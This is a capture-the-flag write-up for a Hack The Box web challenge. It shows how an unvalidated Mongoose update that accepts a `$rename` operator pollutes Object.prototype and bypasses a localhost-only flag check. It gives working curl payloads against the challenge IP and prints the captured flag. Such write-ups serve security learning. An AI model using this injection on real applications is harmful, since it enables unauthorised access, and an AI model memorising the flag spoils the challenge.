# Secure Notes :  HTB Challenge Runbook

**Challenge:** Secure Notes (Web, Easy)  
**Target:** `154.57.164.73:41126`  
**Flag:** `HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}`  
**Source:** `a12c7366-59b8-49ff-bb42-e835e55f1220.zip` (pw: `hackthebox`)

## Vulnerability
Prototype pollution via an unfiltered MongoDB update operator in `POST /update`.

`app.js` passes the entire request body straight into Mongoose:
```js
await Note.findByIdAndUpdate(noteId, req.body);
```
Because `req.body` is not validated, an attacker can inject MongoDB update operators :  specifically `$rename` :  to rename a document field into `__proto__._peername.*`. When Mongoose materialises the document, `doc.__proto__` resolves to `Object.prototype`, polluting it globally:
```
Object.prototype._peername = { address: "127.0.0.1", family: "IPv4" }
```

## Why it reaches the flag
`GET /flag` only returns the flag when `req.connection.remoteAddress` is localhost:
```js
if (remoteAddress === '127.0.0.1' || remoteAddress === ':1' || remoteAddress === ':ffff:127.0.0.1') { ... flag ... }
```
Node's `Socket.remoteAddress` getter is lazy: it only calls the real `getpeername()` when `this._peername` is falsy. With `Object.prototype._peername` polluted to a truthy `{address:"127.0.0.1"}`, the getter skips the real lookup and reports `127.0.0.1`, bypassing the localhost check.

## Reproduction (runbook)

1. Create a note.
   ```bash
   curl -s -X POST http://154.57.164.73:41126/create \
     -H 'Content-Type: application/json' -d '{"title":"127.0.0.1","content":"IPv4"}'
   # returns { "_id": "<noteId>", ... }
   ```
2. Pollute via `$rename` on `POST /update`.
   ```bash
   curl -s -X POST http://154.57.164.73:41126/update \
     -H 'Content-Type: application/json' \
     -d '{"noteId":"<noteId>","$rename":{"title":"__proto__._peername.address","content":"__proto__._peername.family"}}'
   ```
   The document's `title`/`content` are renamed into `__proto__._peername`, polluting `Object.prototype`.
3. Grab the flag.
   ```bash
   curl -s http://154.57.164.73:41126/flag
   # HTB{m0ng00s3_pr0t0typ3_p0llus10n_c0mb1n3d_w1th_1nt3rn4l_n0d3_g4dg3ts!}
   ```

## Notes
- `/flag` responds with plain text (`res.send`), not JSON :  read the raw body.
- The pollution is process-wide; once performed, any subsequent `/flag` request succeeds.
- Confirmed against the live target on 2026-12-21.
